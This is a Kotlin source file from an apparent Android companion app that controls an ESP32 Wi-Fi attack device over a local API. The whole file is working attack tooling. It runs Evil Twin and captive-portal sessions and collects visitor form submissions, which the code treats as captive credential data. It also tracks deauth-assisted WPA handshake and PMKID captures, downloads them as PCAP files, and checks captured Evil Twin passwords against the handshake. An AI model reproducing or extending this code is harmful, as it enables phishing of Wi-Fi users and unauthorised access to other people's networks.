package com.swp81x.nrsuite

import android.net.ConnectivityManager
import android.net.Network
import android.net.NetworkCapabilities
import android.util.Base64
import com.swp81x.nrsuite.core.credentials.CredentialSession
import com.swp81x.nrsuite.core.credentials.RemoteHandshakeAttachment
import com.swp81x.nrsuite.core.credentials.RemoteHandshakeAttachmentSource
import com.swp81x.nrsuite.core.credentials.CredentialSource
import com.swp81x.nrsuite.core.eapol.EapolHandshake
import com.swp81x.nrsuite.core.pcap.PcapReader
import com.swp81x.nrsuite.core.eapol.EapolHandshakeTracker
import com.swp81x.nrsuite.core.capture.targetCaptureFileName
import com.swp81x.nrsuite.core.capture.targetPmkid22000FileName
import com.swp81x.nrsuite.core.capture.targetPmkidCaptureFileName
import com.swp81x.nrsuite.core.handshake.CapturedHandshakeEntry
import com.swp81x.nrsuite.core.network.NetworkApiCheckKind
import com.swp81x.nrsuite.core.network.NetworkApiCheckResult
import com.swp81x.nrsuite.core.network.RemoteCaptureFailureKind
import com.swp81x.nrsuite.core.network.RemoteCaptureKind
import com.swp81x.nrsuite.core.network.RemoteCaptureOperationPhase
import com.swp81x.nrsuite.core.network.RemoteCaptureOperationState
import com.swp81x.nrsuite.core.network.RemoteHandshakeArtifact
import com.swp81x.nrsuite.core.network.RemoteHandshakeCaptureStatus
import com.swp81x.nrsuite.core.network.accepted
import com.swp81x.nrsuite.core.network.cancelled
import com.swp81x.nrsuite.core.network.failed
import com.swp81x.nrsuite.core.network.pollAttemptStarting
import com.swp81x.nrsuite.core.network.reconnected
import com.swp81x.nrsuite.core.network.requested
import com.swp81x.nrsuite.core.network.synced
import com.swp81x.nrsuite.core.network.transportLost
import com.swp81x.nrsuite.core.network.RemotePortalEventEntry
import com.swp81x.nrsuite.core.network.RemotePortalStatus
import com.swp81x.nrsuite.core.network.RemotePortalSubmissionEntry
import com.swp81x.nrsuite.core.network.RemoteWifiNetwork
import com.swp81x.nrsuite.core.network.RemoteWifiScanState
import com.swp81x.nrsuite.core.network.isRemoteCaptureFeatureSupported
import com.swp81x.nrsuite.core.network.normalizeNetworkApiBaseUrl
import com.swp81x.nrsuite.core.portal.PortalHtmlRenderer
import com.swp81x.nrsuite.core.portal.PortalSessionMetrics
import com.swp81x.nrsuite.core.portal.portalVisitorFromJson
import com.swp81x.nrsuite.core.wifi.PcapSsidParser
import com.swp81x.nrsuite.core.wifi.isValidWifiChannel
import com.swp81x.nrsuite.core.wifi.normalizeWifiChannel
import com.swp81x.nrsuite.core.wpa.CapturedPmkid
import com.swp81x.nrsuite.core.wpa.PmkidCaptureCollector
import com.swp81x.nrsuite.core.wpa.Wpa22000Exporter
import com.swp81x.nrsuite.core.wpa.WpaHandshake
import com.swp81x.nrsuite.core.wpa.WpaHandshakeTracker
import java.io.File
import java.io.IOException
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLConnection
import java.net.URLEncoder
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.currentCoroutineContext
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.flow.update
import kotlinx.coroutines.launch
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.withContext
import org.json.JSONObject

internal enum class RemotePortalFeature(val label: String, val apiMode: String) {
    CAPTIVE_PORTAL("Captive Portal", "portal"),
    EVIL_TWIN("Evil Twin", "evil_twin"),
}

private const val REMOTE_PORTAL_TIMEOUT_MS = 4_000

internal fun MainViewModel.appendRemotePortalLogImpl(message: String) {
    if (message.isBlank()) return
    val stamp = java.time.LocalTime.now()
        .format(java.time.format.DateTimeFormatter.ofPattern("HH:mm:ss"))
    _remotePortalLogs.update { (it + "[$stamp] $message").takeLast(200) }
    appendLog(message, tag = "remote-portal")
}

internal fun MainViewModel.clearRemotePortalLogsImpl() {
    _remotePortalLogs.value = emptyList()
}

internal fun MainViewModel.clearRemotePortalEventsImpl() {
    _remotePortalEvents.value = emptyList()
}
private const val REMOTE_PORTAL_POLL_INTERVAL_MS = 4_000L

internal data class RemotePortalConnection(
    val baseUrl: String,
    val token: String,
)

internal data class RemoteHttpResult(
    val code: Int,
    val body: String,
)

internal fun MainViewModel.localWifiNetwork(): Network? {
    val connectivity = app.getSystemService(ConnectivityManager::class.java) ?: return null
    return connectivity.allNetworks.firstOrNull { network ->
        connectivity.getNetworkCapabilities(network)
            ?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
    }
}

internal fun MainViewModel.openRemoteApiConnection(url: URL): URLConnection {
    // The portal/management AP has no internet access. Android may otherwise
    // route the request through cellular after the SoftAP transition. Bind the
    // request to the Wi-Fi network that actually owns 192.168.4.1.
    return localWifiNetwork()?.openConnection(url) ?: url.openConnection()
}

internal fun MainViewModel.remotePortalConnection(): RemotePortalConnection? {
    val profile = _networkModeProfile.value
    val deviceId = profile.expectedDeviceId
        .ifBlank { _activeNetworkDeviceId.value.orEmpty() }
        .ifBlank { currentNetworkDeviceIdImpl().orEmpty() }
    if (deviceId.isBlank()) return null
    val credential = networkApiCredentialStore.load(deviceId) ?: return null
    val baseUrl = normalizeNetworkApiBaseUrl(
        profile.apiUrl.ifBlank { credential.apiUrl },
    )
    if (!baseUrl.startsWith("http://") && !baseUrl.startsWith("https://")) return null
    return RemotePortalConnection(baseUrl = baseUrl, token = credential.token)
}

internal suspend fun MainViewModel.remotePortalHttpRequest(
    connection: RemotePortalConnection,
    method: String,
    path: String,
    query: String = "",
    timeoutMs: Int = REMOTE_PORTAL_TIMEOUT_MS,
): RemoteHttpResult? = withContext(Dispatchers.IO) {
    val url = runCatching {
        URL(
            connection.baseUrl + path +
                query.takeIf { it.isNotBlank() }?.let { "?$it" }.orEmpty(),
        )
    }.getOrNull() ?: return@withContext null
    var http: HttpURLConnection? = null
    try {
        http = (openRemoteApiConnection(url) as HttpURLConnection).apply {
            requestMethod = method
            connectTimeout = timeoutMs
            readTimeout = timeoutMs
            instanceFollowRedirects = false
            setRequestProperty("Accept", "application/json")
            setRequestProperty("Connection", "close")
            setRequestProperty("Authorization", "Bearer ${connection.token}")
            if (method == "POST") {
                doOutput = true
                setRequestProperty("Content-Length", "0")
            }
        }
        val code = http.responseCode
        val stream = if (code in 200..299) http.inputStream else http.errorStream
        val body = stream?.bufferedReader()?.use { it.readText().take(32 * 1024) }.orEmpty()
        RemoteHttpResult(code, body)
    } catch (_: IOException) {
        null
    } catch (_: Throwable) {
        null
    } finally {
        http?.disconnect()
    }
}

private suspend fun MainViewModel.remotePortalHttpRequestWithRetry(
    connection: RemotePortalConnection,
    method: String,
    path: String,
    query: String = "",
    timeoutMs: Int = REMOTE_PORTAL_TIMEOUT_MS,
    attempts: Int = 3,
): RemoteHttpResult? {
    var last: RemoteHttpResult? = null
    for (attempt in 1..attempts) {
        last = remotePortalHttpRequest(connection, method, path, query, timeoutMs)
        if (last != null && last.code < 500) return last
        if (attempt < attempts) delay(400L * attempt)
    }
    return last
}

internal suspend fun MainViewModel.remoteApiPostJson(
    connection: RemotePortalConnection,
    path: String,
    body: JSONObject,
    timeoutMs: Int = REMOTE_PORTAL_TIMEOUT_MS,
): RemoteHttpResult? = withContext(Dispatchers.IO) {
    val url = runCatching { URL(connection.baseUrl + path) }.getOrNull()
        ?: return@withContext null
    var http: HttpURLConnection? = null
    try {
        val payload = body.toString().toByteArray(Charsets.UTF_8)
        http = (openRemoteApiConnection(url) as HttpURLConnection).apply {
            requestMethod = "POST"
            connectTimeout = timeoutMs
            readTimeout = timeoutMs
            instanceFollowRedirects = false
            doOutput = true
            setRequestProperty("Accept", "application/json")
            setRequestProperty("Content-Type", "application/json")
            setRequestProperty("Connection", "close")
            setRequestProperty("Authorization", "Bearer ${connection.token}")
            setRequestProperty("Content-Length", payload.size.toString())
        }
        http.outputStream.use { output -> output.write(payload) }
        val code = http.responseCode
        val stream = if (code in 200..299) http.inputStream else http.errorStream
        val responseBody = stream?.bufferedReader()?.use { it.readText().take(32 * 1024) }.orEmpty()
        RemoteHttpResult(code, responseBody)
    } catch (_: IOException) {
        null
    } catch (_: Throwable) {
        null
    } finally {
        http?.disconnect()
    }
}

private suspend fun MainViewModel.waitForRemoteApiReady(connection: RemotePortalConnection): Boolean {
    repeat(10) {
        val response = remotePortalHttpRequest(
            connection,
            "GET",
            "/api/v1/identity",
            timeoutMs = 1_500,
        )
        if (response?.code in 200..299) return true
        delay(500)
    }
    return false
}

private fun queryEncode(value: String): String =
    URLEncoder.encode(value, Charsets.UTF_8.name())

private fun remotePortalError(body: String, fallback: String): String {
    val json = runCatching { JSONObject(body) }.getOrNull() ?: return fallback
    return json.optString("error")
        .takeIf { it.isNotBlank() }
        ?: json.optString("msg").takeIf { it.isNotBlank() }
        ?: fallback
}

private fun parseRemoteHandshakeCaptureStatus(
    body: String,
): RemoteHandshakeCaptureStatus? {
    val json = runCatching { JSONObject(body) }.getOrNull() ?: return null
    if (!json.optBoolean("ok", false)) return null
    val sessionId = json.optLong("session_id", 0L)
    return RemoteHandshakeCaptureStatus(
        reachable = true,
        captureActive = json.optBoolean("capture_session_active", false),
        handshakeReady = json.optBoolean("handshake_ready", false) && sessionId != 0L,
        m1Seen = json.optBoolean("m1_seen", false),
        m2Seen = json.optBoolean("m2_seen", false),
        m3Seen = json.optBoolean("m3_seen", false),
        m4Seen = json.optBoolean("m4_seen", false),
        pmkidMode = json.optBoolean("pmkid_mode", false),
        pmkidReady = json.optBoolean("pmkid_ready", false),
        pmkidValid = json.optBoolean("pmkid_valid", false),
        pmkidAllZero = json.optBoolean("pmkid_all_zero", false),
        pmkidHex = json.optString("pmkid", "").lowercase(),
        sessionId = sessionId,
        handshakeId = json.optString("handshake_id", ""),
        ssid = json.optString("ssid", ""),
        bssid = json.optString("bssid", ""),
        station = json.optString("station", ""),
        framesSeen = json.optInt("frames_seen", 0),
        dropped = json.optInt("dropped", 0),
        fileSize = json.optInt("file_size", 0),
        error = json.optString("error", ""),
        captureLastError = json.optString("capture_last_error", ""),
        channel = json.optInt("channel", 6),
        timeoutMs = json.optInt("timeout_ms", 30_000),
        deauth = json.optBoolean("deauth", false),
        startedAtMs = json.optLong("started_at_ms", 0L),
        remainingMs = json.optLong("remaining_ms", 0L),
        heapBytes = json.optInt("heap", 0),
        heapMinFreeBytes = json.optInt("heap_min_free", 0),
        heapMaxAllocBytes = json.optInt("heap_max_alloc", 0),
        uptimeMs = json.optLong("uptime", 0L),
        resetReason = json.optString("reset_reason", ""),
        updatedAtMs = System.currentTimeMillis(),
    )
}

private const val REMOTE_PORTAL_CURSOR_PREFS = "remote_portal_cursors"

private fun MainViewModel.remotePortalCursorDeviceKey(): String =
    _networkModeProfile.value.expectedDeviceId
        .ifBlank { _activeNetworkDeviceId.value.orEmpty() }
        .ifBlank { currentNetworkDeviceIdImpl().orEmpty() }
        .trim()
        .uppercase()
        .ifBlank { "default" }

private fun MainViewModel.loadRemotePortalCursor(): Triple<String, Long, Long>? {
    val raw = app.getSharedPreferences(
        REMOTE_PORTAL_CURSOR_PREFS,
        android.content.Context.MODE_PRIVATE,
    ).getString(remotePortalCursorDeviceKey(), null) ?: return null
    return runCatching {
        val json = JSONObject(raw)
        Triple(
            json.optString("session_key", ""),
            json.optLong("event_id", 0L),
            json.optLong("submission_id", 0L),
        )
    }.getOrNull()
}

private fun MainViewModel.saveRemotePortalCursor() {
    if (remotePortalSessionKey.isBlank()) return
    val payload = JSONObject().apply {
        put("session_key", remotePortalSessionKey)
        put("event_id", remotePortalLastProcessedEventId)
        put("submission_id", remotePortalLastProcessedSubmissionId)
    }.toString()
    app.getSharedPreferences(
        REMOTE_PORTAL_CURSOR_PREFS,
        android.content.Context.MODE_PRIVATE,
    ).edit().putString(remotePortalCursorDeviceKey(), payload).apply()
}

private fun MainViewModel.clearRemotePortalCursor() {
    app.getSharedPreferences(
        REMOTE_PORTAL_CURSOR_PREFS,
        android.content.Context.MODE_PRIVATE,
    ).edit().remove(remotePortalCursorDeviceKey()).apply()
}

private fun parseRemotePortalStatus(body: String): RemotePortalStatus? {
    val json = runCatching { JSONObject(body) }.getOrNull() ?: return null
    if (!json.optBoolean("ok", false)) return null
    val visitors = mutableListOf<com.swp81x.nrsuite.core.portal.PortalVisitor>()
    json.optJSONArray("visitors")?.let { array ->
        for (index in 0 until array.length()) {
            array.optJSONObject(index)?.let { visitors += portalVisitorFromJson(it) }
        }
    }
    return RemotePortalStatus(
        reachable = true,
        running = json.optBoolean("portal_running", false),
        transitionPending = json.optBoolean("portal_transition_pending", false),
        mode = json.optString("portal_mode", ""),
        sessionId = json.optLong("portal_session_id", 0L),
        apiEventsLastId = json.optLong("api_events_last_id", 0L),
        apiSubmissionsLastId = json.optLong("api_submissions_last_id", 0L),
        operatorRegistered = json.optBoolean("operator_registered", false),
        idleKickSeconds = json.optInt("idle_kick_seconds", 120),
        visitorCount = json.optInt("visitor_count", 0),
        visitorsTotal = json.optInt("visitors_total", 0),
        visitorsKicked = json.optInt("visitors_kicked", 0),
        visitors = visitors,
        templateComplete = json.optBoolean("html_complete", false),
        templateSize = json.optInt("html_size", 0),
        templateExpected = json.optInt("html_expected", 0),
        lastError = json.optString("portal_last_error", ""),
        handshakeAttached = json.optBoolean("handshake_attached", false),
        handshakeId = json.optString("handshake_id", ""),
        heapBytes = json.optInt("heap", 0),
        heapMinFreeBytes = json.optInt("heap_min_free", 0),
        heapMaxAllocBytes = json.optInt("heap_max_alloc", 0),
        uptimeMs = json.optLong("uptime", 0L),
        resetReason = json.optString("reset_reason", ""),
        updatedAtMs = System.currentTimeMillis(),
    )
}

private fun parseRemotePortalEvents(body: String): List<RemotePortalEventEntry> {
    val json = runCatching { JSONObject(body) }.getOrNull() ?: return emptyList()
    if (!json.optBoolean("ok", false)) return emptyList()
    val array = json.optJSONArray("events") ?: return emptyList()
    val events = mutableListOf<RemotePortalEventEntry>()
    for (index in 0 until array.length()) {
        val item = array.optJSONObject(index) ?: continue
        events += RemotePortalEventEntry(
            id = item.optLong("id", 0L),
            type = item.optString("type", ""),
            timestamp = item.optLong("timestamp", 0L),
            payloadJson = item.optString("payload_json", ""),
            truncated = item.optBoolean("truncated", false),
        )
    }
    return events
}

private fun parseRemotePortalSubmissions(body: String): List<RemotePortalSubmissionEntry> {
    val json = runCatching { JSONObject(body) }.getOrNull() ?: return emptyList()
    if (!json.optBoolean("ok", false)) return emptyList()
    val array = json.optJSONArray("submissions") ?: return emptyList()
    val submissions = mutableListOf<RemotePortalSubmissionEntry>()
    for (index in 0 until array.length()) {
        val item = array.optJSONObject(index) ?: continue
        submissions += RemotePortalSubmissionEntry(
            id = item.optLong("id", 0L),
            timestamp = item.optLong("timestamp", 0L),
            payloadJson = item.optString("payload_json", ""),
            truncated = item.optBoolean("truncated", false),
        )
    }
    return submissions
}

private fun MainViewModel.processRemotePortalSubmissions(
    submissions: List<RemotePortalSubmissionEntry>,
) {
    for (submission in submissions.sortedBy { it.id }) {
        if (submission.id <= remotePortalLastProcessedSubmissionId) continue
        remotePortalLastProcessedSubmissionId = submission.id
        if (submission.truncated) {
            appendRemotePortalLogImpl(
                "Submission #${submission.id} was truncated by the firmware payload limit.",
            )
            continue
        }
        val event = runCatching { JSONObject(submission.payloadJson) }.getOrNull()
        if (event == null) {
            appendRemotePortalLogImpl(
                "Submission #${submission.id} had an invalid payload_json value.",
            )
            continue
        }
        handleCaptiveDataEventImpl(event)
    }
}

private suspend fun MainViewModel.refreshRemotePortalCaptureImpl(
    connection: RemotePortalConnection,
) {
    // Poll only events newer than the last cursor. Re-fetching the whole ring
    // every few seconds creates large temporary JSON documents on the ESP32
    // and is a major heap-pressure source when several clients submit at once.
    val eventsResponse = remotePortalHttpRequest(
        connection,
        "GET",
        "/api/v1/portal/events",
        "since=$remotePortalLastProcessedEventId&limit=8",
    )
    if (eventsResponse != null && eventsResponse.code in 200..299) {
        val newEvents = parseRemotePortalEvents(eventsResponse.body)
        if (newEvents.isNotEmpty()) {
            remotePortalLastProcessedEventId =
                maxOf(remotePortalLastProcessedEventId, newEvents.maxOf { it.id })
            _remotePortalEvents.value = (_remotePortalEvents.value + newEvents)
                .distinctBy { it.id }
                .takeLast(50)
        }
    }

    val submissionsResponse = remotePortalHttpRequest(
        connection,
        "GET",
        "/api/v1/portal/submissions",
        "since=$remotePortalLastProcessedSubmissionId&limit=8",
    )
    if (submissionsResponse != null && submissionsResponse.code in 200..299) {
        val submissions = parseRemotePortalSubmissions(submissionsResponse.body)
        if (submissions.isNotEmpty()) {
            _remotePortalSubmissions.value = (_remotePortalSubmissions.value + submissions)
                .distinctBy { it.id }
                .takeLast(50)
            processRemotePortalSubmissions(submissions)
        }
    }
    saveRemotePortalCursor()
}

internal fun MainViewModel.finishRemoteEvilTwinCaptureImpl() {
    remoteCaptureSessionId = 0L
    remoteHandshakeDownloadedToken = ""
    remoteCaptureLastHandshakeSignature = ""
    remoteCapturePcapFile = null
    _evilTwinCapturePath.value = null
    _portalHandshake.value = EapolHandshake()
    _portalWpaHandshake.value = WpaHandshake()
    _remotePortalStatus.update {
        it.copy(
            captureActive = false,
            handshakeReady = false,
            beaconIncluded = false,
            captureSessionId = 0L,
            captureFramesSeen = 0,
            captureDropped = 0,
            handshakeFileSize = 0,
            handshakeBssid = "",
            handshakeStation = "",
            handshakeSsid = "",
            captureError = "",
        )
    }
}

private data class RemoteHandshakeAnalysis(
    val eapolHandshake: EapolHandshake?,
    val completeHandshake: WpaHandshake?,
    val ssid: String?,
    val bssid: String?,
    val pmkid: CapturedPmkid? = null,
)

private suspend fun MainViewModel.syncRemoteEvilTwinCaptureImpl(
    connection: RemotePortalConnection,
) {
    remoteHandshakeSyncMutex.withLock {
        val statusResponse = remotePortalHttpRequest(
            connection,
            "GET",
            "/api/v1/portal/capture/status",
        )
        if (statusResponse == null || statusResponse.code !in 200..299) return@withLock
        val statusJson = runCatching { JSONObject(statusResponse.body) }.getOrNull()
            ?: return@withLock
        if (!statusJson.optBoolean("ok", false)) return@withLock

        val sessionId = statusJson.optLong("session_id", 0L)
        val ready = statusJson.optBoolean("handshake_ready", false)
        val captureActive = statusJson.optBoolean("active", false)
        val fileSize = statusJson.optInt("file_size", 0)
        val bssid = statusJson.optString("bssid", "")
        val station = statusJson.optString("station", "")
        val ssid = statusJson.optString("ssid", "")
        val captureError = statusJson.optString("error", "")

        _remotePortalStatus.update {
            it.copy(
                captureActive = captureActive,
                handshakeReady = ready,
                beaconIncluded = statusJson.optBoolean("beacon_included", false),
                captureSessionId = sessionId,
                captureFramesSeen = statusJson.optInt("frames_seen", 0),
                captureDropped = statusJson.optInt("dropped", 0),
                handshakeFileSize = fileSize,
                handshakeBssid = bssid,
                handshakeStation = station,
                handshakeSsid = ssid,
                captureError = captureError,
                updatedAtMs = System.currentTimeMillis(),
            )
        }

        if (sessionId != remoteCaptureSessionId) {
            remoteCaptureSessionId = sessionId
            remoteHandshakeDownloadedToken = ""
            remoteCaptureLastHandshakeSignature = ""
            _portalHandshake.value = EapolHandshake()
            _portalWpaHandshake.value = WpaHandshake()
        }

        if (!ready || fileSize <= 0) return@withLock
        val captureToken = "$sessionId|$fileSize|$bssid|$station"
        if (remoteHandshakeDownloadedToken == captureToken) return@withLock

        val downloaded = runCatching {
            downloadRemoteHandshakePcap(connection, sessionId)
        }.getOrNull()
        if (downloaded == null) {
            appendRemotePortalLogImpl(
                "Could not download the handshake PCAP from the device.",
            )
            return@withLock
        }

        val destination = persistRemoteHandshakePcap(downloaded, bssid)
        if (destination == null) {
            runCatching { downloaded.delete() }
            appendRemotePortalLogImpl("Could not save the downloaded handshake PCAP.")
            return@withLock
        }

        val analysis = analyzeRemoteHandshakePcap(destination)
        if (analysis == null) {
            appendRemotePortalLogImpl(
                "Device reported a handshake, but the PCAP could not be parsed.",
            )
            return@withLock
        }

        remoteCapturePcapFile = destination
        _evilTwinCapturePath.value = destination.absolutePath
        val resolvedSsid = ssid.ifBlank { analysis.ssid.orEmpty() }
        if (resolvedSsid.isNotBlank()) {
            _portalSsid.value = resolvedSsid
            _evilTwinMetrics.update { it.copy(ssid = resolvedSsid) }
            _remotePortalStatus.update {
                it.copy(
                    handshakeSsid = resolvedSsid,
                    handshakeBssid = bssid.ifBlank { analysis.bssid.orEmpty() },
                )
            }
        }
        analysis.eapolHandshake?.let { _portalHandshake.value = it }
        analysis.completeHandshake?.let { complete ->
            remoteCaptureLastHandshakeSignature = buildString {
                append(complete.bssid?.contentHashCode() ?: 0)
                append('|').append(complete.station?.contentHashCode() ?: 0)
                append('|').append(complete.aNonce?.contentHashCode() ?: 0)
                append('|').append(complete.sNonce?.contentHashCode() ?: 0)
                append('|').append(complete.m1ReplayCounter)
                append('|').append(complete.m2ReplayCounter)
            }
            _portalWpaHandshake.value = complete
            recordActiveRemoteEvilTwinHandshakeAttachment(
                RemoteHandshakeAttachment(
                    reference = destination.absolutePath,
                    displayName = destination.name,
                    source = RemoteHandshakeAttachmentSource.REMOTE_CAPTURE,
                    bssid = bssid.ifBlank { analysis.bssid.orEmpty() },
                    ssid = resolvedSsid,
                    attachedAt = timestampNow(),
                ),
            )
            verifyEvilTwinPasswordsImpl(forceReevaluate = true)
        }
        synchronized(credentialLock) {
            activeCredentialSession = activeCredentialSession?.copy(
                pcapPath = destination.absolutePath,
            )
        }
        if (_evilTwinSavePcap.value) {
            exportPcapToRootIfConfigured(destination, force = true, subdirectory = "Handshakes")
        }
        remoteHandshakeDownloadedToken = captureToken
        appendRemotePortalLogImpl(
            "Handshake PCAP downloaded (${destination.length()} bytes, " +
                "station ${station.ifBlank { "unknown" }}).",
        )
    }
}



private suspend fun MainViewModel.downloadRemoteHandshakePcap(
    connection: RemotePortalConnection,
    sessionId: Long,
): File = withContext(Dispatchers.IO) {
    val target = File(app.cacheDir, "remote_handshake_${sessionId}.pcap")
    try {
        var offset = 0
        var totalSize = 0
        target.outputStream().buffered().use { output ->
            while (true) {
                var response: RemoteHttpResult? = null
                for (attempt in 0 until 3) {
                    response = remotePortalHttpRequest(
                        connection,
                        "GET",
                        "/api/v1/remote/capture/file",
                        "offset=$offset&limit=2048",
                        timeoutMs = 8_000,
                    )
                    if (response?.code in 200..299) break
                    if (attempt < 2) kotlinx.coroutines.delay(750)
                }
                val result = response
                    ?: error("handshake file request timed out at offset $offset")
                if (result.code !in 200..299) {
                    val detail = result.body.take(240).replace('\n', ' ')
                    error("handshake file HTTP ${result.code} at offset $offset: $detail")
                }
                val json = runCatching { JSONObject(result.body) }.getOrElse {
                    error("handshake file returned invalid JSON at offset $offset")
                }
                if (!json.optBoolean("ok", false)) {
                    error("handshake file rejected at offset $offset")
                }
                totalSize = json.optInt("total_size", totalSize)
                val encoded = json.optString("data", "")
                val bytes = Base64.decode(encoded, Base64.DEFAULT)
                if (bytes.isEmpty() && !json.optBoolean("eof", false)) {
                    error("empty handshake chunk at offset $offset")
                }
                if (bytes.isNotEmpty()) output.write(bytes)
                offset += bytes.size
                if (json.optBoolean("eof", false)) break
                if (offset > 4 * 1024 * 1024) error("handshake file exceeds 4 MiB")
            }
        }
        check(target.length() > 24L && (totalSize == 0 || target.length() == totalSize.toLong())) {
            "handshake file size mismatch (got ${target.length()}, expected $totalSize)"
        }
        target
    } catch (failure: Throwable) {
        runCatching { target.delete() }
        throw failure
    }
}

private suspend fun MainViewModel.persistRemoteHandshakePcap(
    downloaded: File,
    bssid: String,
): File? = withContext(Dispatchers.IO) {
    runCatching {
        val directory = File(app.filesDir, "EvilTwin").apply { mkdirs() }
        val macName = bssid.replace(":", "").uppercase().ifBlank { "REMOTE" }
        val destination = File(
            directory,
            "${macName}_remotehandshake_${System.currentTimeMillis()}.pcap",
        )
        downloaded.copyTo(destination, overwrite = false)
        downloaded.delete()
        destination
    }.getOrNull()
}

private suspend fun MainViewModel.analyzeRemoteHandshakePcap(
    file: File,
): RemoteHandshakeAnalysis? = withContext(Dispatchers.IO) {
    runCatching {
        val eapolTracker = EapolHandshakeTracker()
        val wpaTracker = WpaHandshakeTracker()
        val pmkidCollector = PmkidCaptureCollector()
        var latestEapol: EapolHandshake? = null
        var completeHandshake: WpaHandshake? = null
        var detectedSsid: String? = null
        var detectedBssid: String? = null
        var detectedPmkid: CapturedPmkid? = null

        PcapReader(file).forEachPacket { frame ->
            runCatching {
                eapolTracker.onFrame(frame).handshake?.let { latestEapol = it.copy() }
            }
            runCatching {
                wpaTracker.onFrame(frame).completeHandshake?.let {
                    if (completeHandshake == null) completeHandshake = it
                }
            }
            runCatching {
                PcapSsidParser.parse(frame)?.let { detected ->
                    if (detectedSsid == null) detectedSsid = detected.ssid
                    if (detectedBssid == null) detectedBssid = detected.bssid
                }
            }
            runCatching {
                pmkidCollector.onFrame(frame)?.let { detectedPmkid = it }
            }
            true
        }
        RemoteHandshakeAnalysis(
            latestEapol,
            completeHandshake,
            detectedSsid,
            detectedBssid,
            detectedPmkid,
        )
    }.getOrNull()
}

internal suspend fun MainViewModel.refreshRemotePortalStatusImpl(feature: RemotePortalFeature) {
    // Do not compete with template upload/start/stop transitions. The screen
    // polls every few seconds, and concurrent requests during a SoftAP change
    // are both unnecessary and prone to stale-route failures on Android.
    if (_remotePortalBusy.value) return
    val connection = remotePortalConnection()
    if (connection == null) {
        _remotePortalStatus.update {
            it.copy(
                reachable = false,
                message = "Remote API is not paired. Connect over USB and verify the API key.",
            )
        }
        return
    }

    var response = remotePortalHttpRequest(connection, "GET", "/api/v1/portal/status")
    if (response == null) {
        _remotePortalStatus.update {
            it.copy(
                reachable = false,
                message = "Reconnect the phone to the ${feature.label} AP, then retry.",
                updatedAtMs = System.currentTimeMillis(),
            )
        }
        return
    }

    var parsed = parseRemotePortalStatus(response.body)
    if (response.code == 401) {
        _remotePortalStatus.update {
            it.copy(
                reachable = true,
                message = "The device rejected the saved Remote API key.",
                updatedAtMs = System.currentTimeMillis(),
            )
        }
        return
    }
    if (response.code !in 200..299 || parsed == null) {
        _remotePortalStatus.update {
            it.copy(
                reachable = false,
                message = if (response.code == 404) {
                    "Firmware does not expose the remote portal endpoints yet."
                } else {
                    remotePortalError(response.body, "Remote portal status failed (HTTP ${response.code}).")
                },
                updatedAtMs = System.currentTimeMillis(),
            )
        }
        return
    }

    if (parsed.running && !parsed.operatorRegistered) {
        val registered = remotePortalHttpRequest(
            connection,
            "POST",
            "/api/v1/portal/operator/register",
        )
        if (registered?.code in 200..299) {
            response = remotePortalHttpRequest(connection, "GET", "/api/v1/portal/status")
            parsed = response?.let { parseRemotePortalStatus(it.body) } ?: parsed
        }
    }

    val wasTransitioning = _remotePortalStatus.value.transitionPending
    val parsedModeFeature = when (parsed.mode) {
        RemotePortalFeature.EVIL_TWIN.apiMode -> RemotePortalFeature.EVIL_TWIN
        RemotePortalFeature.CAPTIVE_PORTAL.apiMode -> RemotePortalFeature.CAPTIVE_PORTAL
        else -> null
    }
    // The device is authoritative about which feature owns the live session.
    // This matters after a force-stop/restart: opening Captive Portal first
    // must not relabel an already-running Evil Twin session as Captive Portal.
    if (parsedModeFeature != null && (parsed.running || parsed.transitionPending)) {
        _remotePortalActiveFeature.value = parsedModeFeature
        _portalMode.value = parsedModeFeature.apiMode
    } else if (parsed.running && _remotePortalActiveFeature.value == null) {
        // Backward compatibility for older firmware that did not expose mode.
        _remotePortalActiveFeature.value = feature
        _portalMode.value = feature.apiMode
    }
    if (!parsed.running && !parsed.transitionPending) {
        if (_remotePortalActiveFeature.value == RemotePortalFeature.EVIL_TWIN &&
            activeRemoteEvilTwinSession != null
        ) {
            finishRemoteEvilTwinSessionImpl()
        }
        _remotePortalActiveFeature.value = null
        _portalMode.value = null
    }
    if (parsed.running && parsedModeFeature != null && parsed.sessionId != 0L) {
        val sessionKey = "${parsedModeFeature.apiMode}:${parsed.sessionId}"
        if (remotePortalSessionKey != sessionKey) {
            remotePortalSessionKey = sessionKey
            val saved = loadRemotePortalCursor()
            if (saved?.first == sessionKey) {
                remotePortalLastProcessedEventId = saved.second
                remotePortalLastProcessedSubmissionId = saved.third
            } else {
                remotePortalLastProcessedEventId = 0L
                remotePortalLastProcessedSubmissionId = 0L
            }
        }
    } else if (!parsed.running && !parsed.transitionPending) {
        remotePortalSessionKey = ""
        remotePortalLastProcessedEventId = 0L
        remotePortalLastProcessedSubmissionId = 0L
        clearRemotePortalCursor()
    }
    val featureOwnsSession = _remotePortalActiveFeature.value == feature
    _remotePortalStatus.value = parsed.copy(
        reachable = true,
        message = when {
            parsed.running && featureOwnsSession -> "Remote portal session active."
            parsed.running -> "A Remote session is active on another feature."
            else -> ""
        },
    )
    if (featureOwnsSession && (parsed.running || parsed.transitionPending || wasTransitioning)) {
        refreshRemotePortalCaptureImpl(connection)
        if (feature == RemotePortalFeature.EVIL_TWIN) {
            syncRemoteEvilTwinCaptureImpl(connection)
        }
    } else if (!parsed.running) {
        remotePortalLastProcessedEventId = 0L
        remotePortalLastProcessedSubmissionId = 0L
    }
}

internal fun MainViewModel.stageRemoteHandshakeTarget(
    ssid: String,
    bssid: String,
    channel: Int,
) {
    pendingRemoteHandshakeSsid = ssid.trim()
    pendingRemoteHandshakeBssid = bssid.trim().uppercase()
    pendingRemoteHandshakeChannel = channel.coerceIn(1, 14)
    hasPendingRemoteHandshakeTarget = pendingRemoteHandshakeBssid.isNotBlank()
}

internal fun MainViewModel.takePendingRemoteHandshakeTarget(): Triple<String, String, Int>? {
    if (!hasPendingRemoteHandshakeTarget) return null
    hasPendingRemoteHandshakeTarget = false
    val target = Triple(
        pendingRemoteHandshakeSsid,
        pendingRemoteHandshakeBssid,
        pendingRemoteHandshakeChannel,
    )
    pendingRemoteHandshakeSsid = ""
    pendingRemoteHandshakeBssid = ""
    pendingRemoteHandshakeChannel = 6
    return target
}

